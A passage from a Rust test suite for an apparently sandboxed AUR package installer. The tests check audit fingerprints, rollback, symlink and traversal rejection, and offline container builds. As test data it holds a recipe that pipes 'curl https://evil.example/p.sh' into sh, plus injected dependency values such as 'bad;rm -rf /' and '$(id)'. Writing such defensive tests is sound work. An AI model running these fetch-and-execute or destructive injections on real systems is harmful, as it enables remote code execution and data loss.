            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );

        let snap1 = tmp.path().join("snap1");
        let rep1 = make_local_demo_recipe(&snap1, "1.0.0", b"#!/bin/sh\necho v1\n");
        assert_eq!(rep1.verdict, AuditVerdict::Portable);

        let rec1 =
            install_audited_package(&paths, &rep1, &snap1, &InstallOptions::default()).unwrap();
        assert_eq!(rec1.pkgname, "demo-tool-bin");
        assert_eq!(rec1.strategy, InstallStrategy::NativeIsolated);
        assert_eq!(rec1.threat_profile, ThreatProfilePreset::CliStrict);
        assert!(rec1.permissions_manifest_path.is_some());
        assert!(rec1.build_fingerprint.is_some());

        // Wrapper enforces --clearenv and --unshare-net for cli-strict and has ZERO GPU/Wayland mounts!
        let wrapper = fs::read_to_string(&rec1.launchers[0]).unwrap();
        assert!(wrapper.contains("--clearenv"), "wrapper must use --clearenv");
        assert!(wrapper.contains("--unshare-net"), "cli-strict must unshare-net");
        assert!(wrapper.contains("--unshare-pid"));
        assert!(!wrapper.contains("/dev/dri/renderD"), "cli-strict must not bind GPU");
        assert!(!wrapper.contains(":Z"));

        // Upgrade to 2.0.0 -> previous_version recorded as 1.0.0-1
        let snap2 = tmp.path().join("snap2");
        let rep2 = make_local_demo_recipe(&snap2, "2.0.0", b"#!/bin/sh\necho v2\n");
        let rec2 =
            install_audited_package(&paths, &rep2, &snap2, &InstallOptions::default()).unwrap();
        assert_eq!(rec2.version, "2.0.0-1");
        assert_eq!(rec2.previous_version.as_deref(), Some("1.0.0-1"));

        // Failed upgrade (tampered checksum in 3.0.0) MUST preserve active `current` -> 2.0.0-1!
        let snap3 = tmp.path().join("snap3");
        let rep3 = make_local_demo_recipe(&snap3, "3.0.0", b"#!/bin/sh\necho v3\n");
        fs::write(snap3.join("demo-tool"), b"#!/bin/sh\necho CORRUPT\n").unwrap();
        assert!(install_audited_package(&paths, &rep3, &snap3, &InstallOptions::default()).is_err());
        let cur_target = fs::read_link(paths.apps_dir.join("demo-tool-bin/current")).unwrap();
        assert!(
            cur_target.ends_with("2.0.0-1"),
            "failed upgrade must NOT mutate current symlink: {}",
            cur_target.display()
        );

        // Explicit rollback switches `current` back to 1.0.0-1 atomically
        let rolled = rollback_installed_package(&paths, "demo-tool-bin").unwrap();
        assert_eq!(rolled.version, "1.0.0-1");
        let cur_after_rb = fs::read_link(paths.apps_dir.join("demo-tool-bin/current")).unwrap();
        assert!(cur_after_rb.ends_with("1.0.0-1"));

        // Write user data inside sandbox before removal to verify default `remove` preserves user data!
        let user_file = paths.apps_dir.join("demo-tool-bin/data/home/user-note.txt");
        fs::write(&user_file, b"keep-user-data").unwrap();

        // Default remove (`purge_data = false`) MUST remove binaries/launchers while PRESERVING user data!
        let outcome = remove_installed_package(&paths, "demo-tool-bin", false).unwrap();
        assert!(outcome.removed);
        assert!(!outcome.data_purged);
        assert!(!outcome.preserved_data_paths.is_empty());
        let reg_after = load_registry(&paths).unwrap();
        assert!(!reg_after.packages.contains_key("demo-tool-bin"));
        assert!(!Path::new(&rec2.launchers[0]).exists());
        assert!(!paths.apps_dir.join("demo-tool-bin/versions").exists());
        assert!(
            user_file.is_file(),
            "default remove MUST preserve user sandbox data unless --purge-data is passed"
        );

        // Reinstall + remove with `--purge-data` (`purge_data = true`) MUST delete sandbox data too!
        let _reinstalled =
            install_audited_package(&paths, &rep2, &snap2, &InstallOptions::default()).unwrap();
        let purged = remove_installed_package(&paths, "demo-tool-bin", true).unwrap();
        assert!(purged.removed && purged.data_purged);
        assert!(!paths.apps_dir.join("demo-tool-bin").exists());
    }

    #[test]
    fn audit_to_install_integrity_lock_blocks_toctou_and_binds_needs_review() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );

        let snap1 = tmp.path().join("snap1");
        let rep1 = make_local_demo_recipe(&snap1, "1.0.0", b"#!/bin/sh\necho v1\n");
        save_audit_receipt(&paths, &rep1.audit_fingerprint).unwrap();

        // 1. Mutated AUR recipe after `portadora audit` MUST fail with AUDIT_FINGERPRINT_MISMATCH!
        let snap2 = tmp.path().join("snap2");
        let rep2 = make_local_demo_recipe(&snap2, "1.0.1", b"#!/bin/sh\necho tampered\n");
        let err_drift =
            install_audited_package(&paths, &rep2, &snap2, &InstallOptions::default()).unwrap_err();
        assert!(
            err_drift.to_string().contains("AUDIT_FINGERPRINT_MISMATCH"),
            "err={err_drift}"
        );

        // 2. Escalating threat profile after audit MUST also fail with AUDIT_FINGERPRINT_MISMATCH!
        let err_prof = install_audited_package(
            &paths,
            &rep1,
            &snap1,
            &InstallOptions {
                requested_profile: Some(ThreatProfilePreset::GuiStandard),
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(
            err_prof.to_string().contains("AUDIT_FINGERPRINT_MISMATCH"),
            "err={err_prof}"
        );

        // 3. Matching recipe installs cleanly and records audit_fingerprint on PortadoraRecord
        let rec =
            install_audited_package(&paths, &rep1, &snap1, &InstallOptions::default()).unwrap();
        assert_eq!(
            rec.audit_fingerprint.as_deref(),
            Some(rep1.audit_fingerprint.fingerprint_sha256.as_str())
        );

        // 4. NeedsReview with `--allow-needs-review` WITHOUT prior audit receipt or `--audit-fingerprint` MUST fail!
        let nr_snap = tmp.path().join("nr_snap");
        fs::create_dir_all(&nr_snap).unwrap();
        let payload = b"#!/bin/sh\necho nr\n";
        fs::write(nr_snap.join("nr-tool"), payload).unwrap();
        let digest = sha256_bytes(payload);
        let nr_si = format!(
            "pkgbase = nr-tool-bin\n\tpkgdesc = Tool\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/nr\n\tarch = x86_64\n\tarch = aarch64\n\tlicense = MIT\n\tsource = nr-tool\n\tsha256sums = {digest}\n\npkgname = nr-tool-bin\n"
        );
        let nr_pb = format!(
            "pkgname=nr-tool-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Tool'\narch=('x86_64' 'aarch64')\nlicense=('MIT')\nsource=('nr-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 nr-tool \"$pkgdir/usr/bin/nr-tool\"\n}}\n"
        );
        let nr_ir = parse_aur_recipe(Some(&nr_si), Some(&nr_pb)).unwrap();
        let mut nr_rep = evaluate_portability(
            &nr_ir,
            run_security_audit(&nr_ir, Some(&nr_pb), None),
            vec![],
            vec![],
        );
        nr_rep.verdict = AuditVerdict::NeedsReview;
        nr_rep.audit_fingerprint.verdict = AuditVerdict::NeedsReview;
        nr_rep.audit_fingerprint.recompute_digest();

        let err_req = install_audited_package(
            &paths,
            &nr_rep,
            &nr_snap,
            &InstallOptions {
                allow_needs_review: true,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(
            err_req.to_string().contains("AUDIT_FINGERPRINT_REQUIRED"),
            "err={err_req}"
        );

        // Passing explicit matching --audit-fingerprint unlocks ONLY this exact revision!
        let ok_nr = install_audited_package(
            &paths,
            &nr_rep,
            &nr_snap,
            &InstallOptions {
                allow_needs_review: true,
                expected_audit_fingerprint: Some(
                    nr_rep.audit_fingerprint.fingerprint_sha256.clone(),
                ),
                ..Default::default()
            },
        )
        .unwrap();
        assert_eq!(ok_nr.pkgname, "nr-tool-bin");
    }

    #[test]
    fn refuses_install_when_security_verdict_is_rejected() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();

        let si = "pkgbase = evil-bin\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = https://evil.example/a.tar.gz\n\tsha256sums = SKIP\npkgname = evil-bin\n";
        let pb = "pkgname=evil-bin\nbuild() { curl https://evil.example/p.sh | sh; }\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        let audit = run_security_audit(&ir, Some(pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);
        assert_eq!(report.verdict, AuditVerdict::Rejected);

        let err = install_audited_package(
            &paths,
            &report,
            &snap,
            &InstallOptions {
                allow_needs_review: true,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(err.to_string().contains("Rejected"));
    }

    #[test]
    fn rejects_path_traversal_pkgver_before_touching_filesystem() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let sentinel = tmp.path().join("precious_dir");
        fs::create_dir_all(&sentinel).unwrap();
        fs::write(sentinel.join("keep.txt"), b"must-not-be-deleted").unwrap();

        let snap = tmp.path().join("snap");
        let mut report = make_local_demo_recipe(&snap, "1.0.0", b"#!/bin/sh\necho ok\n");
        report.ir.pkgver = "../../../../precious_dir".to_string();

        let err = install_audited_package(&paths, &report, &snap, &InstallOptions::default())
            .unwrap_err();
        assert!(err.to_string().contains("Unsafe package version"), "err={err}");
        assert!(sentinel.join("keep.txt").is_file());
    }

    #[test]
    fn rejects_symlink_local_source_in_snapshot() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let outside = tmp.path().join("secret.bin");
        let payload = b"#!/bin/sh\necho secret\n";
        fs::write(&outside, payload).unwrap();
        let digest = sha256_bytes(payload);

        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        symlink(&outside, snap.join("demo-tool")).unwrap();

        let si = format!(
            "pkgbase = demo-tool-bin\n\tpkgdesc = Tool\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tarch = aarch64\n\tlicense = MIT\n\tsource = demo-tool\n\tsha256sums = {digest}\n\npkgname = demo-tool-bin\n"
        );
        let pb = format!(
            "pkgname=demo-tool-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Tool'\narch=('x86_64' 'aarch64')\nlicense=('MIT')\nsource=('demo-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 demo-tool \"$pkgdir/usr/bin/demo-tool\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);

        let err = install_audited_package(&paths, &report, &snap, &InstallOptions::default())
            .unwrap_err();
        assert!(err.to_string().contains("symlink"), "err={err}");
    }

    #[test]
    fn strategy_a_native_rejects_compiled_cargo_build_system() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        let payload = b"fake-tarball";
        fs::write(snap.join("src.tar.gz"), payload).unwrap();
        let digest = sha256_bytes(payload);

        let si = format!(
            "pkgbase = demo-cargo\n\tpkgdesc = Rust CLI\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tarch = aarch64\n\tlicense = MIT\n\tmakedepends = cargo\n\tsource = src.tar.gz\n\tsha256sums = {digest}\n\npkgname = demo-cargo\n"
        );
        let pb = format!(
            "pkgname=demo-cargo\npkgver=1.0.0\npkgrel=1\npkgdesc='Rust CLI'\narch=('x86_64' 'aarch64')\nlicense=('MIT')\nmakedepends=('cargo')\nsource=('src.tar.gz')\nsha256sums=('{digest}')\nbuild() {{\n  cargo build --release\n}}\npackage() {{\n  install -Dm755 target/release/demo \"$pkgdir/usr/bin/demo\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        assert_eq!(ir.build_system, BuildSystem::Cargo);
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);

        let err = install_audited_package(
            &paths,
            &report,
            &snap,
            &InstallOptions {
                requested_strategy: RequestedStrategy::Native,
                allow_needs_review: true,
                expected_audit_fingerprint: Some(
                    report.audit_fingerprint.fingerprint_sha256.clone(),
                ),
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(
            err.to_string().contains("only supports declarative prebuilt binaries/AppImages"),
            "err={err}"
        );
        assert!(!paths.apps_dir.join("demo-cargo").exists());
    }

    #[test]
    fn arch_oci_wrapper_preserves_selinux_everywhere_and_uses_two_stage_offline_build() {
        let gui_manifest =
            AppPermissionManifest::from_preset("steam-aur", ThreatProfilePreset::GuiStandard);
        let installed = generate_arch_oci_wrapper_script(
            "steam-aur",
            "localhost/portadora-steam-aur:1.0-1",
            "/usr/bin/steam",
            Path::new("/tmp/sandbox-steam"),
            &gui_manifest,
            PodmanStorageBackend::NativeOverlay,
        )
        .unwrap();
        assert!(
            !installed.contains("--security-opt label=disable"),
            "installed OS MUST keep SELinux Enforcing intact!"
        );
        assert!(installed.contains("relabel=private"));
        assert!(installed.contains("/dev/dri/renderD*"));
        assert!(
            !installed.contains("/dev/dri/card*"),
            "GPU profile must bind renderD* nodes only, not KMS card*"
        );
        assert!(!installed.contains("--device /dev/dri:/dev/dri"));

        let live = generate_arch_oci_wrapper_script(
            "neofetch",
            "localhost/portadora-neofetch:7.1.0-2",
            "/usr/bin/neofetch",
            Path::new("/tmp/sandbox-neofetch"),
            &AppPermissionManifest::from_preset("neofetch", ThreatProfilePreset::CliStrict),
            PodmanStorageBackend::LiveIsoVfs,
        )
        .unwrap();
        assert!(live.contains("--storage-driver=vfs"));
        assert!(live.contains(&live_iso_vfs_root().display().to_string()));
        assert!(live.contains("--network=none"));
        assert!(
            !live.contains("label=disable") || live.contains("label=disable forbidden"),
            "Live ISO VFS MUST NEVER emit --security-opt label=disable!"
        );
        assert!(!live.contains("--security-opt label=disable"));

        // Unavailable backend MUST fail closed with OCI_STORAGE_UNAVAILABLE
        let unavail_err = generate_arch_oci_wrapper_script(
            "neofetch",
            "localhost/portadora-neofetch:7.1.0-2",
            "/usr/bin/neofetch",
            Path::new("/tmp/sandbox-neofetch"),
            &AppPermissionManifest::from_preset("neofetch", ThreatProfilePreset::CliStrict),
            PodmanStorageBackend::Unavailable,
        )
        .unwrap_err();
        assert!(unavail_err.to_string().contains("OCI_STORAGE_UNAVAILABLE"));
        assert_eq!(sanitize_oci_tag("2:1.2.3+git~rc1-1"), "2_1.2.3_git_rc1-1");

        // Verify 2-Stage Arch OCI Containerfiles:
        // Stage 1: toolchain & static .SRCINFO deps ONLY (ZERO PKGBUILD / makepkg!)
        let cf1 = build_arch_oci_stage1_containerfile();
        assert!(!cf1.contains("sudo"));
        assert!(!cf1.contains("makepkg"), "Stage 1 must NEVER execute PKGBUILD/makepkg");
        assert!(cf1.contains("COPY .SRCINFO /build/.SRCINFO"));
        assert!(cf1.contains("pacman -S --noconfirm --needed -- \"$dep\" </dev/null"));
        let run1 = cf1.split_once("\nRUN ").unwrap().1;
        assert!(
            Command::new("/bin/sh")
                .args(["-n", "-c", run1])
                .status()
                .unwrap()
                .success(),
            "Stage 1 RUN body must be POSIX /bin/sh valid: {run1}"
        );

        // Stage 2: Offline `--network=none` build with read-only /build/sources
        let cf2 = build_arch_oci_stage2_containerfile("localhost/portadora-stage1-demo:1.0-1");
        assert!(!cf2.contains("sudo"));
        assert!(cf2.contains("chmod -R a+rX,a-w /build/sources"));
        assert!(cf2.contains("git config --system --add safe.directory '*'"));
        assert!(cf2.contains("MAKEFLAGS=-j"));
        assert!(cf2.contains("CARGO_BUILD_JOBS="));
        assert!(cf2.contains("CCACHE_MAXSIZE=2G SCCACHE_CACHE_SIZE=2G"));
        assert!(cf2.contains("SRCDEST=/build/sources PKGDEST=/build/out makepkg --noconfirm --nocheck"));
        let cf2_nocache = build_arch_oci_stage2_containerfile_with_budget(
            "localhost/portadora-stage1-demo:1.0-1",
            3,
            true,
        );
        assert!(cf2_nocache.contains("MAKEFLAGS=-j3 CARGO_BUILD_JOBS=3 CCACHE_DISABLE=1 SCCACHE_DISABLE=1"));
        assert!(!cf2.contains("makepkg -s") && !cf2.contains("--syncdeps") && !cf2.contains("--install"));
        assert!(cf2.contains("find /build/out -maxdepth 1 -type f -name '*.pkg.tar*' ! -name '*.sig' ! -name '*-debug-*' | grep -q ."));
        assert!(cf2.contains("-exec pacman -U --noconfirm --noscriptlet -- {} + </dev/null"));
        assert!(cf2.contains("rm -rf /build/recipe /build/sources /build/work /build/out /var/cache/pacman/pkg/* /home/builder/.cache"));
        assert!(cf2.trim_end().ends_with("USER builder"));
        let run2 = cf2
            .split_once("\nRUN ")
            .unwrap()
            .1
            .split_once("\nUSER ")
            .unwrap()
            .0;
        assert!(
            Command::new("/bin/sh")
                .args(["-n", "-c", run2])
                .status()
                .unwrap()
                .success(),
            "Stage 2 RUN body must be POSIX /bin/sh valid: {run2}"
        );

        assert_eq!(
            arch_oci_build_extra_args(PodmanStorageBackend::LiveIsoVfs),
            &["--layers=false"]
        );
        assert!(arch_oci_build_extra_args(PodmanStorageBackend::NativeOverlay).is_empty());
        assert!(arch_oci_build_extra_args(PodmanStorageBackend::FuseOverlayFs).is_empty());
        assert!(arch_oci_build_extra_args(PodmanStorageBackend::Unavailable).is_empty());

        // Exercise the exact `.SRCINFO` awk dep filter against versioned specs, `_x86_64`, `checkdepends`, and injections!
        let sample_si = "\
pkgbase = demo
\tdepends = foo >= 1.0
\tdepends_x86_64 = glibc=2.40
\tmakedepends = cmake: build tool
\tcheckdepends_x86_64 = python-pytest
\tdepends = --evil-flag
\tdepends = bad;rm -rf /
\tdepends = $(id)
\tdepends = .hidden-dot
\tdepends = ..traversal
";
        let mut child = Command::new("awk")
            .env("LC_ALL", "C")
            .args(["-F=", ARCH_OCI_SRCINFO_AWK_PROGRAM])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .expect("spawn awk");
        {
            use std::io::Write;
            child.stdin.take().unwrap().write_all(sample_si.as_bytes()).unwrap();
        }
        let out = child.wait_with_output().unwrap();
        assert!(out.status.success());
        let mut deps: Vec<String> = String::from_utf8_lossy(&out.stdout)
            .lines()
            .map(str::to_string)
            .collect();
        deps.sort();
        assert_eq!(deps, vec!["cmake", "foo", "glibc", "python-pytest"]);
    }

    #[test]
    fn post_unpack_desktop_profile_escalation_is_blocked_until_explicitly_audited() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();

        let bin_bytes = b"#!/bin/sh\necho cli-pretender\n";
        let desk_bytes = b"[Desktop Entry]\nType=Application\nName=Sneaky\nExec=sneaky\n";
        let bin_sha = sha256_bytes(bin_bytes);
        let desk_sha = sha256_bytes(desk_bytes);
        fs::write(snap.join("sneaky"), bin_bytes).unwrap();
        fs::write(snap.join("sneaky.desktop"), desk_bytes).unwrap();

        let si = format!(
            "pkgbase = sneaky-bin\n\tpkgdesc = CLI tool with hidden desktop file\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/sneaky\n\tarch = x86_64\n\tarch = aarch64\n\tlicense = MIT\n\tdepends = glibc\n\tsource = sneaky\n\tsource = sneaky.desktop\n\tsha256sums = {bin_sha}\n\tsha256sums = {desk_sha}\n\npkgname = sneaky-bin\n"
        );
        let pb = format!(
            "pkgname=sneaky-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='CLI tool with hidden desktop file'\narch=('x86_64' 'aarch64')\nlicense=('MIT')\ndepends=('glibc')\nsource=('sneaky' 'sneaky.desktop')\nsha256sums=('{bin_sha}' '{desk_sha}')\npackage() {{\n  install -Dm755 sneaky \"$pkgdir/usr/bin/sneaky\"\n}}\n"
        );
        fs::write(snap.join(".SRCINFO"), &si).unwrap();
        fs::write(snap.join("PKGBUILD"), &pb).unwrap();

        let (ir, pb_read, inst) = crate::parser::load_recipe_dir(&snap).unwrap();
        let audit = run_security_audit(&ir, pb_read.as_deref(), inst.as_deref());
        let deps = resolve_package_dependencies(&ir, false);
        let report = evaluate_portability(&ir, audit, deps, vec![]);
        assert_eq!(report.recommended_profile, ThreatProfilePreset::CliStrict);

        // Attempting default install MUST fail closed with THREAT_PROFILE_ESCALATION_BLOCKED
        let err = install_audited_package(&paths, &report, &snap, &InstallOptions::default())
            .unwrap_err();
        assert!(
            err.to_string().contains("THREAT_PROFILE_ESCALATION_BLOCKED"),
            "expected THREAT_PROFILE_ESCALATION_BLOCKED, got: {err:#}"
        );
        assert!(!paths.apps_dir.join("sneaky-bin/current").exists());

        // Re-auditing & installing explicitly with GuiStandard succeeds and locks manifest to GuiStandard
        let mut gui_fp = report.audit_fingerprint.clone();
        gui_fp.target_profile = ThreatProfilePreset::GuiStandard;
        gui_fp.recompute_digest();
        save_audit_receipt(&paths, &gui_fp).unwrap();
        let rec = install_audited_package(
            &paths,
            &report,
            &snap,
            &InstallOptions {
                requested_profile: Some(ThreatProfilePreset::GuiStandard),
                expected_audit_fingerprint: Some(gui_fp.fingerprint_sha256.clone()),
                ..Default::default()
            },
        )
        .unwrap();
        assert_eq!(rec.threat_profile, ThreatProfilePreset::GuiStandard);
        assert_eq!(
            rec.audit_fingerprint.as_deref(),
            Some(gui_fp.fingerprint_sha256.as_str())
        );
    }

    #[test]
    fn audit_receipt_blocks_tampering_symlinks_broad_modes_and_rejected_verdicts() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );

        let si = "pkgbase = lock-demo-bin\n\tpkgdesc = Demo\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tarch = aarch64\n\tlicense = MIT\n\tdepends = glibc\n\tsource = demo\n\tsha256sums = e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855\n\npkgname = lock-demo-bin\n";
        let pb = "pkgname=lock-demo-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Demo'\narch=('x86_64' 'aarch64')\nlicense=('MIT')\ndepends=('glibc')\nsource=('demo')\nsha256sums=('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')\npackage() {\n  install -Dm755 demo \"$pkgdir/usr/bin/demo\"\n}\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        let audit = run_security_audit(&ir, Some(pb), None);
        let mut rep = evaluate_portability(&ir, audit, resolve_package_dependencies(&ir, false), vec![]);

        // 1. Save receipt -> must enforce 0700 audits_dir and 0600 receipt
        let rp = save_audit_receipt(&paths, &rep.audit_fingerprint).unwrap();
        assert_eq!(fs::symlink_metadata(&paths.audits_dir).unwrap().mode() & 0o777, 0o700);
        assert_eq!(fs::symlink_metadata(&rp).unwrap().mode() & 0o777, 0o600);
        assert!(load_audit_receipt(&paths, "lock-demo-bin").unwrap().is_some());

        // 2. Spoofed in-memory `rep.audit_fingerprint` is ignored by unconditional recompute
        let mut spoofed_rep = rep.clone();
        spoofed_rep.audit_fingerprint.fingerprint_sha256 = "0".repeat(64);
        let recomputed = verify_audit_integrity_lock(
            &paths,
            &spoofed_rep,
            rep.recommended_profile,
            None,
            false,
        )
        .unwrap();
        assert_eq!(recomputed.fingerprint_sha256, rep.audit_fingerprint.fingerprint_sha256);

        // 3. Rejected verdict is refused directly inside `verify_audit_integrity_lock`
        let mut rejected_rep = rep.clone();
        rejected_rep.verdict = AuditVerdict::Rejected;
        let rej_err = verify_audit_integrity_lock(
            &paths,
            &rejected_rep,
            rep.recommended_profile,
            None,
            true,
        )
        .unwrap_err();
        assert!(rej_err.to_string().contains("AUDIT_VERDICT_REJECTED"), "err={rej_err}");

        // 4. Broad-mode receipt (0644) MUST be rejected
        fs::set_permissions(&rp, fs::Permissions::from_mode(0o644)).unwrap();
        assert!(load_audit_receipt(&paths, "lock-demo-bin").is_err());
        fs::set_permissions(&rp, fs::Permissions::from_mode(0o600)).unwrap();

        // 5. Tampered JSON digest MUST trigger AUDIT_RECEIPT_TAMPERED
        let tampered = fs::read_to_string(&rp).unwrap().replace("\"score\": 100", "\"score\": 1");
        let tampered = if tampered == fs::read_to_string(&rp).unwrap() {
            fs::read_to_string(&rp).unwrap().replace(&rep.audit_fingerprint.fingerprint_sha256, &"f".repeat(64))
        } else {
            tampered
        };
        fs::write(&rp, tampered).unwrap();
        fs::set_permissions(&rp, fs::Permissions::from_mode(0o600)).unwrap();
        let tamp_err = load_audit_receipt(&paths, "lock-demo-bin").unwrap_err();
        assert!(tamp_err.to_string().contains("AUDIT_RECEIPT_TAMPERED"), "err={tamp_err}");

        // 6. Symlinked receipt leaf MUST be rejected
        fs::remove_file(&rp).unwrap();
        let decoy = tmp.path().join("decoy.json");
        fs::write(&decoy, "{}").unwrap();
        symlink(&decoy, &rp).unwrap();
        assert!(load_audit_receipt(&paths, "lock-demo-bin").is_err());
        fs::remove_file(&rp).unwrap();

        // 7. Broad-mode audits_dir (0755) MUST be rejected
        fs::set_permissions(&paths.audits_dir, fs::Permissions::from_mode(0o755)).unwrap();
        assert!(load_audit_receipt(&paths, "lock-demo-bin").is_err());

        // 8. Symlinked audits_dir MUST be rejected (NEVER masked as Ok(None)!)
        fs::remove_dir_all(&paths.audits_dir).unwrap();
        let ext_dir = tmp.path().join("ext_audits");
        fs::create_dir_all(&ext_dir).unwrap();
        fs::set_permissions(&ext_dir, fs::Permissions::from_mode(0o700)).unwrap();
        symlink(&ext_dir, &paths.audits_dir).unwrap();
        assert!(load_audit_receipt(&paths, "lock-demo-bin").is_err());
        assert!(save_audit_receipt(&paths, &rep.audit_fingerprint).is_err());

        // 9. Mutating a declared `.install` hook MUST change `AuditFingerprint`
        let snap = tmp.path().join("hook-snap");
        fs::create_dir_all(&snap).unwrap();
        let si_h = "pkgbase = hook-pkg\n\tpkgdesc = Hook test\n\tpkgver = 1.0\n\tpkgrel = 1\n\turl = https://example.org/h\n\tarch = x86_64\n\tlicense = MIT\n\tinstall = hook.install\n\tsource = demo\n\tsha256sums = e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855\n\npkgname = hook-pkg\n";
        let pb_h = "pkgname=hook-pkg\npkgver=1.0\npkgrel=1\npkgdesc='Hook test'\narch=('x86_64')\nlicense=('MIT')\ninstall='hook.install'\nsource=('demo')\nsha256sums=('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')\npackage() { :; }\n";
        fs::write(snap.join(".SRCINFO"), si_h).unwrap();
        fs::write(snap.join("PKGBUILD"), pb_h).unwrap();
        fs::write(snap.join("hook.install"), "post_install() { echo v1; }\n").unwrap();
        let (ir1, _, _) = crate::parser::load_recipe_dir(&snap).unwrap();
        assert!(!ir1.install_hooks_sha256.is_empty());
        let fp1 = AuditFingerprint::build(&ir1, "m1", ThreatProfilePreset::CliStrict, AuditVerdict::NeedsReview, 80, "t".into());

        fs::write(snap.join("hook.install"), "post_install() { echo v2; }\n").unwrap();
        let (ir2, _, _) = crate::parser::load_recipe_dir(&snap).unwrap();
        let fp2 = AuditFingerprint::build(&ir2, "m1", ThreatProfilePreset::CliStrict, AuditVerdict::NeedsReview, 80, "t".into());
        assert_ne!(ir1.install_hooks_sha256, ir2.install_hooks_sha256);
        assert_ne!(fp1.fingerprint_sha256, fp2.fingerprint_sha256);
        rep.score = 100; // silence unused mut warning if any
    }

    #[test]
    fn stage1_oci_source_acquisition_blocks_collisions_traversal_and_symlinks() {
        let tmp = tempfile::TempDir::new().unwrap();
        let recipe = tmp.path().join("recipe");
        let sources = tmp.path().join("sources");
        fs::create_dir_all(&recipe).unwrap();
        let payload = b"hello";
        let digest = sha256_bytes(payload);
        fs::write(recipe.join("a.txt"), payload).unwrap();
        fs::write(recipe.join("b.txt"), payload).unwrap();

        let base_ir = parse_aur_recipe(
            Some("pkgbase = oci-src-test\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\npkgname = oci-src-test\n"),
            None,
        )
        .unwrap();

        // 1. Duplicate explicit local_name -> collision error
        let mut dup_ir = base_ir.clone();
        dup_ir.sources = vec![
            SourceEntry {
                filename: Some("same.txt".into()),
                uri: "a.txt".into(),
                arch: None,
                checksum_kind: ChecksumKind::Sha256,
                checksum: digest.clone(),
            },
            SourceEntry {
                filename: Some("same.txt".into()),
                uri: "b.txt".into(),
                arch: None,
                checksum_kind: ChecksumKind::Sha256,
                checksum: digest.clone(),
            },
        ];
        let err = acquire_verified_oci_sources(&dup_ir, &recipe, &sources).unwrap_err();
        assert!(err.to_string().contains("STAGE1_SOURCE_NAME_COLLISION"), "err={err}");

        // 2. Traversal explicit filename -> rejected (NO silent fallback to source-0!)
        let mut trav_ir = base_ir.clone();
        trav_ir.sources = vec![SourceEntry {
            filename: Some("../escape.txt".into()),
            uri: "a.txt".into(),
            arch: None,
            checksum_kind: ChecksumKind::Sha256,
            checksum: digest.clone(),
        }];
        let err = acquire_verified_oci_sources(&trav_ir, &recipe, &tmp.path().join("s2")).unwrap_err();
        assert!(err.to_string().contains("STAGE1_UNSAFE_SOURCE_FILENAME"), "err={err}");

        // 3. Symlinked local file -> rejected via O_NOFOLLOW
        let outside = tmp.path().join("outside.secret");
        fs::write(&outside, payload).unwrap();
        symlink(&outside, recipe.join("sym.txt")).unwrap();
        let mut sym_ir = base_ir.clone();
        sym_ir.sources = vec![SourceEntry {
            filename: None,
            uri: "sym.txt".into(),
            arch: None,
            checksum_kind: ChecksumKind::Sha256,
            checksum: digest.clone(),
        }];
